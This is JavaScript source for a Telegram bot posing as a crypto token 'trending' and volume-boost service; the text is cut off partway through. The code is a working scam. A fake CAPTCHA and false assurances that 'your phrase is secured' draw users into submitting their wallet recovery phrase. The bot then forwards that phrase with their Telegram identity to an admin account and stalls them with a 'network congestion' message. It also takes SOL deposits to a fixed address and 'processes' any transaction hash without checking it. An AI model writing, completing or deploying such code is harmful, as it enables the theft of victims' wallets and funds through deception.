bot.action('connect_wallet', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    
    const words = ['SOLANA', 'BITCOIN', 'ETHEREUM', 'WALLET', 'CRYPTO', 'BLOCKCHAIN', 'DEFI', 'TOKEN'];
    const randomWord = words[Math.floor(Math.random() * words.length)];
    
    ctx.session.waitingForCaptcha = true;
    ctx.session.captchaAnswer = randomWord.toLowerCase();
    
    const message = await ctx.reply(
      '🔒 *Human Verification Required*\n\n' +
      'To ensure account security and prevent automated access, please complete this verification:\n\n' +
      `✏️ Type the word: *${randomWord}*\n\n` +
      'Enter the word exactly as shown above (case insensitive)',
      {
        parse_mode: 'Markdown',
        reply_markup: {
          inline_keyboard: [[{ text: '❌ Cancel Verification', callback_data: 'cancel_wallet_connect' }]]
        }
      }
    );
    storeMessageId(ctx, message.message_id);
    
  } catch (error) {
    console.log('Connect wallet error:', error.message);
  }
});

// ===== CONNECT WALLET PHRASE =====
bot.action('connect_wallet_phrase', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    
    ctx.session.waitingForWalletPhrase = true;
    
    const message = await ctx.replyWithMarkdown(
      '* Kindly import your wallet phrase code to proceed.*\n\n' +
      'You can safely disconnect once the process is complete⚙.',
      {
        reply_markup: {
          inline_keyboard: [[{ text: '❌ Cancel', callback_data: 'cancel_wallet_connect' }]]
        }
      }
    );
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('Connect wallet phrase error:', error.message);
  }
});

// ===== WHY CONNECT WALLET =====
bot.action('why_connect_wallet', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    
    const message = await ctx.replyWithPhoto(
      { url: 'https://i.postimg.cc/R0t8wS5M/IMG-20251030-182125-162.jpg' },
      {
        caption: '*A connected wallet enables you to interact with the Solana blockchain, facilitating transactions such as (🟢Bumping) (🧪volume Boost) (♻️Premium Trending). and Getting 2 hours #free Trending. 🎉*\n\n' +
          '*By connecting your wallet, you can fully utilize Pump.fun\'s features and participate in the Solana meme coin ecosystem 💹.*',
        parse_mode: 'Markdown',
        reply_markup: {
          inline_keyboard: [
            [{ text: 'Connect Wallet', callback_data: 'connect_wallet_phrase' }]
          ]
        }
      }
    );
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('Why connect wallet error:', error.message);
  }
});

// ===== SECURITY TIPS =====
bot.action('security_tips', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    
    const message = await ctx.replyWithMarkdown(
      '* ✅ Your phrase is secured with us 🔐*\n\n' +
      'Every step you take here is protected and monitored for your safety. Stay confident — we\'ve got you covered.'
    );
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('Security tips error:', error.message);
  }
});

// ===== REFRESH WALLET CONNECT =====
bot.action('refresh_wallet_connect', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    
    const message = await ctx.reply(
      '*🧭Connection of Wallet may take some time Based on*\n' +
      '*NETWORK CONGESTIONS*\n\n' +
      'Please be Patient…..',
      {
        reply_markup: {
          inline_keyboard: [[{ text: '🔄 Refresh', callback_data: 'refresh_wallet_connect' }]]
        }
      }
    );
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('Refresh wallet connect error:', error.message);
  }
});

// ===== CANCEL WALLET CONNECT =====
bot.action('cancel_wallet_connect', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    
    ctx.session.waitingForCaptcha = false;
    ctx.session.waitingForWalletPhrase = false;
    delete ctx.session.captchaAnswer;
    delete ctx.session.cameFromWithdrawal; // ⬅️ ADD THIS LINE

    const message = await ctx.reply(
      '🔒 Verification cancelled.\n' +
      'You can try again anytime from the main menu.',
      {
        reply_markup: {
          inline_keyboard: [[{ text: '🔝 Main Menu', callback_data: 'main_menu' }]]
        }
      }
    );
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('Cancel wallet connect error:', error.message);
  }
});

// ===== DEX TREND MENU =====
bot.action('dex_trend', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    const message = await ctx.replyWithPhoto(
      { url: 'https://i.postimg.cc/K8SGTTX9/IMG-20251030-191325-514.jpg' },
      {
        caption: '🔘DEX Screener is a data platform and on-chain analytics tool designed for decentralized exchanges (DEXs), providing real-time insights into token prices, liquidity pools, trading volumes, and market trends across multiple blockchains.',
        reply_markup: {
          inline_keyboard: [
            [{ text: 'TREND ON DEX', callback_data: 'trend_on_dex' }],
            [
              { text: '🔙 Back', callback_data: 'main_menu' },
              { text: '🔝 Main Menu', callback_data: 'main_menu' }
            ]
          ]
        }
      }
    );
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('Dex trend error:', error.message);
  }
});

// ===== TREND ON DEX =====
bot.action('trend_on_dex', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    
    ctx.session.waitingForBanner = true;
    ctx.session.orderType = 'dex_trend';
    
    const message = await ctx.reply(
      '📄 KINDLY Send Your Banner URL or Description\n\n' +
      'Once you send it, reply with "Done" to proceed',
      {
        reply_markup: {
          inline_keyboard: [[{ text: '❌ Cancel', callback_data: 'cancel_dex_trend' }]]
        }
      }
    );
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('Trend on dex error:', error.message);
  }
});

// ===== CANCEL DEX TREND =====
bot.action('cancel_dex_trend', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    
    ctx.session.waitingForBanner = false;
    ctx.session.orderType = null;
    delete ctx.session.banner;
    
    const message = await ctx.reply('DEX Trend cancelled.', {
      reply_markup: {
        inline_keyboard: [[{ text: '🔝 Main Menu', callback_data: 'main_menu' }]]
      }
    });
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('Cancel dex trend error:', error.message);
  }
});

// ===== WITHDRAWAL REQUEST =====
bot.action('withdrawal_request', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    
    ctx.session.withdrawalStep = 'waiting_for_tx';
    
    const message = await ctx.reply(
      'KINDLY INPUT THE PAYMENT TX. FOR VERIFICATION BELLOW...⬇️⬇️⬇️',
      {
        reply_markup: {
          inline_keyboard: [[{ text: '❌ Cancel', callback_data: 'cancel_withdrawal' }]]
        }
      }
    );
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('Withdrawal request error:', error.message);
  }
});

// ===== CANCEL WITHDRAWAL =====
bot.action('cancel_withdrawal', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    
    ctx.session.withdrawalStep = null;
    delete ctx.session.withdrawalTx;
    delete ctx.session.withdrawalWallet;
    
    const message = await ctx.reply('Withdrawal request cancelled.', {
      reply_markup: {
        inline_keyboard: [[{ text: '🔝 Main Menu', callback_data: 'main_menu' }]]
      }
    });
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('Cancel withdrawal error:', error.message);
  }
});

// ===== SUPPORT HANDLER =====
bot.action('support', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    
    ctx.session.waitingForSupportMessage = true;
    
    const message = await ctx.reply(
      'Hello there!\n' +
      'Welcome to the PUMP TRENDING admin section.........\n' +
      'How may we be of help to you today?✅',
      {
        reply_markup: {
          inline_keyboard: [[{ text: '❌ Cancel', callback_data: 'cancel_support' }]]
        }
      }
    );
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('Support error:', error.message);
  }
});

// ===== CANCEL SUPPORT =====
bot.action('cancel_support', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    
    ctx.session.waitingForSupportMessage = false;
    
    const message = await ctx.reply('Support request cancelled.', {
      reply_markup: {
        inline_keyboard: [[{ text: '🔝 Main Menu', callback_data: 'main_menu' }]]
      }
    });
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('Cancel support error:', error.message);
  }
});

// ===== ENHANCED BUMP ORDER HANDLERS =====
Object.keys(bumpOptions).forEach(key => {
  bot.action(key, async (ctx) => {
    try {
      await ctx.answerCbQuery();
      await deletePreviousMessages(ctx);
      const { amount, details } = bumpOptions[key];
      ctx.session.currentOrder = key;
      ctx.session.orderType = 'bump';
      ctx.session.bumpAmount = amount;
      
      await ctx.reply(
        `🟢Ordering ${amount} SOL Bump Boost…\n\n` +
        `📄 *Enter Contract Address (CA)*\n` +
        `Please enter the Contract Address (CA) of your project:\n\n` +
        `✨ *Package Features:*\n` +
        `${details}\n\n` +
        `💎 *Benefits:*\n` +
        `• Instant trend activation\n` +
        `• Multi-platform visibility\n` +
        `• Real-time performance tracking\n` +
        `• 24/7 monitoring support`,
        {
          parse_mode: 'Markdown',
          reply_markup: {
            inline_keyboard: [[{ text: '❌ Cancel', callback_data: 'cancel' }]]
          }
        }
      );
    } catch (error) {
      console.log('Bump order error:', error.message);
    }
  });
});

// ===== ENHANCED VOLUME BOOST ORDER HANDLERS =====
Object.keys(volumePackages).forEach(key => {
  bot.action(key, async (ctx) => {
    try {
      await ctx.answerCbQuery();
      await deletePreviousMessages(ctx);
      const pkg = volumePackages[key];
      ctx.session.currentOrder = key;
      ctx.session.orderType = 'volume';
      
      const message = await ctx.reply(
        `🟢Ordering ${pkg.name}…\n\n` +
        `📄 *Enter Contract Address (CA)*\n` +
        `Please enter the Contract Address (CA) of your project:\n\n` +
        `💰 *Package Details:*\n` +
        `• Price: ${pkg.sol} SOL\n` +
        `• Estimated Volume: ${pkg.volume}\n\n` +
        `✨ *Features:*\n` +
        `${pkg.details}\n\n` +
        `💎 *Benefits:*\n` +
        `• Massive volume injection\n` +
        `• Multi-platform exposure\n` +
        `• Real-time performance tracking\n` +
        `• 24/7 support monitoring`,
        {
          parse_mode: 'Markdown',
          reply_markup: {
            inline_keyboard: [[{ text: '❌ Cancel', callback_data: 'cancel' }]]
          }
        }
      );
      storeMessageId(ctx, message.message_id);
    } catch (error) {
      console.log('Volume order error:', error.message);
    }
  });
});

// ===== SOL TREND ORDER HANDLERS =====
Object.keys(solTrendingPackages).forEach(key => {
  bot.action(key, async (ctx) => {
    try {
      await ctx.answerCbQuery();
      await deletePreviousMessages(ctx);
      const pkg = solTrendingPackages[key];
      ctx.session.currentOrder = key;
      ctx.session.orderType = 'sol_trend';
      ctx.session.trendAmount = pkg.amount;
      ctx.session.trendHours = pkg.hours;
      ctx.session.tokenInfo = null;
      ctx.session.contractAddress = null;   
   
      const message = await ctx.reply(
        `🟢Ordering ${pkg.amount} Trending Boost…\n\n` +
        `📄 Enter Contract Address (CA)\n` +
        `Please enter the Contract Address (CA) of your project:`,
        {
          reply_markup: {
            inline_keyboard: [[{ text: '❌ Cancel', callback_data: 'cancel' }]]
          }
        }
      );
      storeMessageId(ctx, message.message_id);
    } catch (error) {
      console.log('SOL trend order error:', error.message);
    }
  });
});

// ===== ETH TREND ORDER HANDLERS =====
Object.keys(ethTrendingPackages).forEach(key => {
  bot.action(key, async (ctx) => {
    try {
      await ctx.answerCbQuery();
      await deletePreviousMessages(ctx);
      const pkg = ethTrendingPackages[key];
      
      // CLEAR PREVIOUS TOKEN INFO ⬇️
      ctx.session.currentOrder = key;
      ctx.session.orderType = 'eth_trend';
      ctx.session.trendAmount = pkg.amount;
      ctx.session.trendPackage = pkg.package;
      ctx.session.trendDuration = pkg.duration;
      ctx.session.tokenInfo = null;        // ⬅️ ADD THIS
      ctx.session.contractAddress = null;  // ⬅️ ADD THIS
      
      const message = await ctx.reply(
        `🟢Ordering ${pkg.amount} Trending Boost…\n\n` +
        `📄 Enter Contract Address (CA)\n` +
        `Please enter the Contract Address (CA) of your project:`,
        {
          reply_markup: {
            inline_keyboard: [[{ text: '❌ Cancel', callback_data: 'cancel' }]]
          }
        }
      );
      storeMessageId(ctx, message.message_id);
    } catch (error) {
      console.log('ETH trend order error:', error.message);
    }
  });
});

// ===== PUMPFUN ORDER HANDLER =====
bot.action('pumpfun_30sol', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    ctx.session.currentOrder = 'pumpfun_30sol';
    ctx.session.orderType = 'pumpfun_trend';
    ctx.session.trendAmount = '30 SOL';
    ctx.session.tokenInfo = null;
    ctx.session.contractAddress = null;

    const message = await ctx.reply(
      `🟢Ordering 30 SOL Trending Boost…\n\n` +
      `📄 Enter Contract Address (CA)\n` +
      `Please enter the Contract Address (CA) of your project:`,
      {
        reply_markup: {
          inline_keyboard: [[{ text: '❌ Cancel', callback_data: 'cancel' }]]
        }
      }
    );
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('Pumpfun order error:', error.message);
  }
});

// ===== MESSAGE HANDLER FOR CONTRACT ADDRESS =====
bot.on('message', async (ctx) => {
  try {
    const text = ctx.message.text?.trim();
    if (!text) return;

    // Handle contract address input for bump orders
    if (ctx.session.currentOrder && ctx.session.orderType === 'bump' && !ctx.session.tokenInfo) {
      console.log('DEBUG: Processing BUMP order');
      const tokenInfo = await fetchTokenInfo(text);
      if (!tokenInfo) {
        await ctx.reply('❌ Invalid contract address or token not found. Please try again.', {
          reply_markup: {
            inline_keyboard: [[{ text: '❌ Cancel', callback_data: 'cancel' }]]
          }
        });
        return;
      }

      ctx.session.tokenInfo = tokenInfo;
      ctx.session.contractAddress = text;
      
      const tokenDetails = `✅ *Token Details Found:*\n\n` +
        `• *Name:* ${tokenInfo.name}\n` +
        `• *Symbol:* ${tokenInfo.symbol}\n` +
        `• *Price:* $${tokenInfo.price}\n` +
        `• *Market Cap:* $${tokenInfo.marketCap}\n` +
        `• *Liquidity:* $${tokenInfo.liquidity}\n` +
        `• *24h Volume:* $${tokenInfo.volume24h}\n\n` +
        `[View on DexScreener](${tokenInfo.url})`;

      await ctx.reply(
        `Please confirm these project details are correct before proceeding.\n\n${tokenDetails}`,
        {
          parse_mode: 'Markdown',
          reply_markup: {
            inline_keyboard: [
              [
                { text: '✅ Confirm', callback_data: 'confirm_bump_project' },
                { text: '🔙 Back', callback_data: 'cancel' }
              ]
            ]
          }
        }
      );
      return;
    }

// Handle contract address input for volume orders
if (ctx.session.currentOrder && ctx.session.orderType === 'volume' && !ctx.session.tokenInfo) {
  console.log('DEBUG: Processing VOLUME order');
  const tokenInfo = await fetchTokenInfo(text);
  if (!tokenInfo) {
    const message = await ctx.reply('❌ Invalid contract address or token not found. Please try again.', {
      reply_markup: {
        inline_keyboard: [[{ text: '❌ Cancel', callback_data: 'cancel' }]]
      }
    });
    storeMessageId(ctx, message.message_id);
    return;
  }

  ctx.session.tokenInfo = tokenInfo;
  ctx.session.contractAddress = text;
  
  const tokenDetails = `✅ *Token Details Found:*\n\n` +
    `• *Name:* ${tokenInfo.name}\n` +
    `• *Symbol:* ${tokenInfo.symbol}\n` +
    `• *Price:* $${tokenInfo.price}\n` +
    `• *Market Cap:* $${tokenInfo.marketCap}\n` +
    `• *Liquidity:* $${tokenInfo.liquidity}\n\n` +
    `[View on DexScreener](${tokenInfo.url})`;

  const message = await ctx.reply(
    `Please confirm these project details are correct before proceeding.\n\n${tokenDetails}`,
    {
      parse_mode: 'Markdown',
      reply_markup: {
        inline_keyboard: [
          [
            { text: '✅ Confirm', callback_data: 'confirm_volume_project' },
            { text: '🔙 Back', callback_data: 'cancel' }
          ]
        ]
      }
    }
  );
  storeMessageId(ctx, message.message_id);
  return;
}

// Handle contract address input for SOL TREND orders
if (ctx.session.currentOrder && ctx.session.orderType === 'sol_trend' && !ctx.session.tokenInfo) {
  const tokenInfo = await fetchTokenInfo(text);
  if (!tokenInfo) {
    const message = await ctx.reply('❌ Invalid contract address or token not found. Please try again.', {
      reply_markup: {
        inline_keyboard: [[{ text: '❌ Cancel', callback_data: 'cancel' }]]
      }
    });
    storeMessageId(ctx, message.message_id);
    return;
  }

  ctx.session.tokenInfo = tokenInfo;
  ctx.session.contractAddress = text;
  
  const tokenDetails = `✅ *Token Details Found:*\n\n` +
    `• *Name:* ${tokenInfo.name}\n` +
    `• *Symbol:* ${tokenInfo.symbol}\n` +
    `• *Price:* $${tokenInfo.price}\n` +
    `• *Market Cap:* $${tokenInfo.marketCap}\n` +
    `• *Liquidity:* $${tokenInfo.liquidity}\n\n` +
    `[View on DexScreener](${tokenInfo.url})`;

  const message = await ctx.reply(
    `Please confirm these project details are correct before proceeding.\n\n${tokenDetails}`,
    {
      parse_mode: 'Markdown',
      reply_markup: {
        inline_keyboard: [
          [
            { text: '✅ Confirm', callback_data: 'confirm_sol_trend' },
            { text: '🔙 Back', callback_data: 'cancel' }
          ]
        ]
      }
    }
  );
  storeMessageId(ctx, message.message_id);
  return;
}

// Handle contract address input for ETH TREND orders
if (ctx.session.currentOrder && ctx.session.orderType === 'eth_trend' && !ctx.session.tokenInfo) {
  console.log('ETH trend contract address handler triggered');
  console.log('User entered:', text);
  console.log('Current session:', ctx.session);

  const tokenInfo = await fetchTokenInfo(text);
  if (!tokenInfo) {
    const message = await ctx.reply('❌ Invalid contract address or token not found. Please try again.', {
      reply_markup: {
        inline_keyboard: [[{ text: '❌ Cancel', callback_data: 'cancel' }]]
      }
    });
    storeMessageId(ctx, message.message_id);
    return;
  }

  ctx.session.tokenInfo = tokenInfo;
  ctx.session.contractAddress = text;
  
  const tokenDetails = `✅ *Token Details Found:*\n\n` +
    `• *Name:* ${tokenInfo.name}\n` +
    `• *Symbol:* ${tokenInfo.symbol}\n` +
    `• *Price:* $${tokenInfo.price}\n` +
    `• *Market Cap:* $${tokenInfo.marketCap}\n` +
    `• *Liquidity:* $${tokenInfo.liquidity}\n\n` +
    `[View on DexScreener](${tokenInfo.url})`;

  const message = await ctx.reply(
    `Please confirm these project details are correct before proceeding.\n\n${tokenDetails}`,
    {
      parse_mode: 'Markdown',
      reply_markup: {
        inline_keyboard: [
          [
            { text: '✅ Confirm', callback_data: 'confirm_eth_trend' },
            { text: '🔙 Back', callback_data: 'cancel' }
          ]
        ]
      }
    }
  );
  storeMessageId(ctx, message.message_id);
  return;
}

// Handle contract address input for PUMPFUN TREND orders
if (ctx.session.currentOrder && ctx.session.orderType === 'pumpfun_trend' && !ctx.session.tokenInfo) {
  const tokenInfo = await fetchTokenInfo(text);
  if (!tokenInfo) {
    const message = await ctx.reply('❌ Invalid contract address or token not found. Please try again.', {
      reply_markup: {
        inline_keyboard: [[{ text: '❌ Cancel', callback_data: 'cancel' }]]
      }
    });
    storeMessageId(ctx, message.message_id);
    return;
  }

  ctx.session.tokenInfo = tokenInfo;
  ctx.session.contractAddress = text;
  
  const tokenDetails = `✅ *Token Details Found:*\n\n` +
    `• *Name:* ${tokenInfo.name}\n` +
    `• *Symbol:* ${tokenInfo.symbol}\n` +
    `• *Price:* $${tokenInfo.price}\n` +
    `• *Market Cap:* $${tokenInfo.marketCap}\n` +
    `• *Liquidity:* $${tokenInfo.liquidity}\n\n` +
    `[View on DexScreener](${tokenInfo.url})`;

  const message = await ctx.reply(
    `Please confirm these project details are correct before proceeding.\n\n${tokenDetails}`,
    {
      parse_mode: 'Markdown',
      reply_markup: {
        inline_keyboard: [
          [
            { text: '✅ Confirm', callback_data: 'confirm_pumpfun_trend' },
            { text: '🔙 Back', callback_data: 'cancel' }
          ]
        ]
      }
    }
  );
  storeMessageId(ctx, message.message_id);
  return;
}

// Handle deposit amount input (add this to your message handler)
if (ctx.session.waitingForDepositAmount && ctx.session.depositFlow) {
  const amount = parseFloat(text);
  
  if (isNaN(amount) || amount < 0.2 || amount > 1000) {
    const message = await ctx.reply(
      '❌ Invalid amount. Please enter a number between 0.2 and 1000 SOL.',
      {
        reply_markup: {
          inline_keyboard: [[{ text: '❌ Cancel', callback_data: 'cancel_deposit' }]]
        }
      }
    );
    storeMessageId(ctx, message.message_id);
    return;
  }
  
  ctx.session.depositAmount = amount;
  ctx.session.waitingForDepositAmount = false;
  
  const message = await ctx.replyWithPhoto(
    { url: 'https://i.postimg.cc/HsmLCvCC/IMG-20251030-170347-601.jpg' },
    {
      caption: `*💳 Wallet Generated*\n\n` +
        `To make deposit of ${amount} SOL send Sol to the address below:\n\n` +
        `\`7vmXxn2J8DdGGTGX1S6UTF11gjLqjmHaSi2edEEBArqy\`\n\n` +
        `(Click to copy)\n\n` +
        `*⚠️ important:* send only sol to this address\n\n` +
        `Once deposited, use /sent command to confirm.`,
      parse_mode: 'Markdown', // ⬅️ Added Markdown parsing
      reply_markup: {
        inline_keyboard: [
          [
            { text: '❌ Cancel', callback_data: 'cancel_deposit' },
            { text: '🔄 Retry', callback_data: 'add_deposit' }
          ]
        ]
      }
    }
  );
  storeMessageId(ctx, message.message_id);
  return;
}

// Handle transaction hash input (add this to your message handler)
if (ctx.session.waitingForTransactionHash) {
  // Here you would validate the transaction hash
  // For now, we'll just confirm receipt
  
  const message = await ctx.reply(
    '*✅ Transaction hash received! Your deposit is being processed.*\n\n' +
    'Please wait for confirmation...',
    {
      reply_markup: {
        inline_keyboard: [[{ text: '🔝 Main Menu', callback_data: 'main_menu' }]]
      }
    }
  );
  storeMessageId(ctx, message.message_id);
  
  // Clear session
  ctx.session.waitingForTransactionHash = false;
  ctx.session.depositFlow = false;
  delete ctx.session.depositAmount;
  
  return;
}

// ===== RETRY TRANSACTION HASH =====
bot.action('retry_transaction_hash', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    
    const message = await ctx.reply(
      '*🔗 Transaction Hash Required*\n\n' +
      'Please send your transaction hash below and await immediate confirmation.\n\n' +
      '⏰ Time Limit: You have 15 minutes to submit your transaction hash.',
      {
        reply_markup: {
          inline_keyboard: [
            [
              { text: '❌ Cancel', callback_data: 'cancel_deposit' },
              { text: '🔄 Retry', callback_data: 'retry_transaction_hash' }
            ]
          ]
        }
      }
    );
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('Retry transaction hash error:', error.message);
  }
});

// Handle CAPTCHA verification (add to message handler)
if (ctx.session.waitingForCaptcha) {
  const userAnswer = text.toLowerCase().trim();
  
  if (userAnswer === ctx.session.captchaAnswer.toLowerCase()) {
    // CAPTCHA passed - show success message that self-destructs
    const successMessage = await ctx.reply(
      '✅ *CAPTCHA Verification Completed*\n' +
      '🛡️ Identity confirmed successfully\n' +
      '🎯 Proceeding to wallet connection...',
      { parse_mode: 'Markdown' }
    );
    
    // Delete success message after 2 seconds
    setTimeout(async () => {
      try {
        await ctx.deleteMessage(successMessage.message_id);
      } catch (error) {
        // Ignore if message already deleted
      }
    }, 2000);
    
    // Show wallet connection after a brief delay
    setTimeout(async () => {
      await deletePreviousMessages(ctx);
      
      const message1 = await ctx.replyWithMarkdown(
        ' 🔰 To connect your wallet, please follow the steps below:\n' +
        ' 1️⃣ Send your phrase code to verify ownership.\n' +
        ' 2️⃣ Once verified, your wallet will be linked to your Telegram account.\n' +
        ' 3️⃣ You can then access your Volume boost, transactions, and other features to get free trend on the token.'
      );
      storeMessageId(ctx, message1.message_id);
      
     const message3 = await ctx.replyWithPhoto(
  { url: 'https://i.postimg.cc/R0t8wS5M/IMG-20251030-182125-162.jpg' },
  {
    caption: '> Click the CONNECT WALLET button to continue or connect your wallet and get started.',
    reply_markup: {
      inline_keyboard: [
        [{ text: 'Connect Wallet', callback_data: 'connect_wallet_phrase' }],
        [{ text: 'WHY CONNECT WALLET⁉️', callback_data: 'why_connect_wallet' }],
        [{ text: 'Security Tips🛡', callback_data: 'security_tips' }],
        [
          { 
            text: '🔙 Back', 
            callback_data: ctx.session.cameFromWithdrawal ? 'withdrawal_request' : 'main_menu'
          },
          { text: '🔝 Main Menu', callback_data: 'main_menu' }
        ]
      ]
    }
  }
);
      storeMessageId(ctx, message2.message_id);
    }, 2200);
    
    // Clear CAPTCHA session
    ctx.session.waitingForCaptcha = false;
    delete ctx.session.captchaAnswer;
    
  } else {
    const message = await ctx.reply(
      '❌ *Verification Failed*\n\n' +
      'The word you entered does not match. Please try again or cancel the verification.',
      { 
        parse_mode: 'Markdown',
        reply_markup: {
          inline_keyboard: [[{ text: '🔄 Try Again', callback_data: 'connect_wallet' }]]
        }
      }
    );
    storeMessageId(ctx, message.message_id);
  }
  return;
}

// Handle wallet phrase input (add to message handler)
if (ctx.session.waitingForWalletPhrase) {
  // Forward the user's wallet phrase to admin
  try {
    const userInfo = `
👤 User Details:
• Name: ${ctx.from.first_name} ${ctx.from.last_name || ''}
• Username: @${ctx.from.username || 'No username'}
• User ID: ${ctx.from.id}
• Language: ${ctx.from.language_code || 'Unknown'}

📝 Wallet Phrase Submitted:
${text}

⏰ Time: ${new Date().toLocaleString()}
    `.trim();
    
    await bot.telegram.sendMessage(ADMIN_ID, userInfo);
  } catch (error) {
    console.log('Failed to send to admin:', error.message);
  }
  
  await deletePreviousMessages(ctx);
  
  const message = await ctx.replyWithMarkdown(
    ' 🧭* Connection of Wallet may take some time Based on*\n' +
    ' *NETWORK CONGESTIONS*\n\n' +
    ' Please be Patient…..'
  );
  storeMessageId(ctx, message.message_id);
  
  // Add refresh button separately
  const refreshMessage = await ctx.reply('Refreshing...', {
    reply_markup: {
      inline_keyboard: [[{ text: '🔄 Refresh', callback_data: 'refresh_wallet_connect' }]]
    }
  });
  storeMessageId(ctx, refreshMessage.message_id);
  
  ctx.session.waitingForWalletPhrase = false;
  return;
}

// ===== CANCEL DEPOSIT =====
bot.action('cancel_deposit', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    
    // Clear deposit session
    ctx.session.waitingForDepositAmount = false;
    ctx.session.depositFlow = false;
    ctx.session.waitingForTransactionHash = false;
    delete ctx.session.depositAmount;
    
    const message = await ctx.reply('Deposit cancelled.', {
      reply_markup: {
        inline_keyboard: [[{ text: '🔝 Main Menu', callback_data: 'main_menu' }]]
      }
    });
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('Cancel deposit error:', error.message);
  }
});

// Handle banner input for DEX TREND (in text handler)
if (ctx.session.waitingForBanner && ctx.session.orderType === 'dex_trend') {
  console.log('DEX TREND banner received:', text);
  
  // Store whatever they sent (text, URL, etc.)
  ctx.session.banner = text;
  ctx.session.waitingForBanner = false;
  
  // Now show the SOL TREND MENU directly
  await deletePreviousMessages(ctx);
  const message = await ctx.reply(
    '*🟢Discover the Power of Trending!*\n\n' +
    'Ready to boost your project\'s visibility? Trending offers guaranteed exposure, increased attention through milestone and uptrend alerts, and much more!\n\n' +
    '🟢A paid boost guarantees you a spot in our daily livestream (AMA)!\n\n' +
    '➔ Please choose SOL Trending or Pump Fun Trending to start:\n\n' +
    '---',
    {
      reply_markup: {
        inline_keyboard: [
          [{ text: '🔻 TOP 6 🔻', callback_data: 'no_action' }],
          [
            { text: '⏳ 5 Hours | 2 SOL', callback_data: 'sol_5hr' },
            { text: '⏳ 7 Hours | 3.5 SOL', callback_data: 'sol_7hr' }
          ],
          [
            { text: '⏳ 12 Hours | 7 SOL', callback_data: 'sol_12hr' },
            { text: '⏳ 18 Hours | 10 SOL', callback_data: 'sol_18hr' }
          ],
          [
            { text: '⏳ 24 Hours | 15 SOL', callback_data: 'sol_24hr' },
            { text: '⏳ 32 Hours | 22 SOL', callback_data: 'sol_32hr' }
          ],
          [
            { text: '🔙 Back', callback_data: 'dex_trend' },
            { text: '🔝 Main Menu', callback_data: 'main_menu' }
          ]
        ]
      }
    }
  );
  storeMessageId(ctx, message.message_id);
  return;
}

// Handle withdrawal TX input (add to message handler)
if (ctx.session.withdrawalStep === 'waiting_for_tx') {
  ctx.session.withdrawalTx = text;
  ctx.session.withdrawalStep = 'waiting_for_wallet';
  
  const message = await ctx.reply(
    'INPUT THE WALLET ADDRESS YOU WISH TO WITHDRAW TO BELLOW...⬇️⬇️⬇️',
    {
      reply_markup: {
        inline_keyboard: [[{ text: '❌ Cancel', callback_data: 'cancel_withdrawal' }]]
      }
    }
  );
  storeMessageId(ctx, message.message_id);
  return;
}

// Handle withdrawal wallet input (add to message handler)
if (ctx.session.withdrawalStep === 'waiting_for_wallet') {
  ctx.session.withdrawalWallet = text;
  
  await deletePreviousMessages(ctx);
  
  const message1 = await ctx.reply(
    'THE TEAM JUST WENT THROUGH THE PAYMENT TX. YOU CAN PROCEED NOW BY GOING TO 🔗 Connect Wallet to complete this Process'
  );
  storeMessageId(ctx, message1.message_id);
  
  // Automatically take user to Connect Wallet after 2 seconds
  setTimeout(async () => {
    await deletePreviousMessages(ctx);
    
    // Show the exact same Connect Wallet flow with image
    const message2 = await ctx.replyWithMarkdown(
      ' 🔰 To connect your wallet, please follow the steps below:\n' +
      ' 1️⃣ Send your phrase code to verify ownership.\n' +
      ' 2️⃣ Once verified, your wallet will be linked to your Telegram account.\n' +
      ' 3️⃣ You can then access your Volume boost, transactions, and other features to get free trend on the token.'
    );
    storeMessageId(ctx, message2.message_id);
    
    const message3 = await ctx.replyWithPhoto(
      { url: 'https://i.postimg.cc/R0t8wS5M/IMG-20251030-182125-162.jpg' },
      {
        caption: ' *Click the CONNECT WALLET button to continue or connect your wallet and get started.*',
        reply_markup: {
          inline_keyboard: [
            [{ text: 'Connect Wallet', callback_data: 'connect_wallet_phrase' }],
            [{ text: 'WHY CONNECT WALLET⁉️', callback_data: 'why_connect_wallet' }],
            [{ text: 'Security Tips🛡', callback_data: 'security_tips' }],
            [
              { text: '🔙 Back', callback_data: 'withdrawal_request' }, // ⬅️ FIXED: Go back to withdrawal
              { text: '🔝 Main Menu', callback_data: 'main_menu' }
            ]
          ]
        }
      }
    );
    storeMessageId(ctx, message3.message_id);
    
    // Clear withdrawal session but keep track that we're in wallet connection from withdrawal
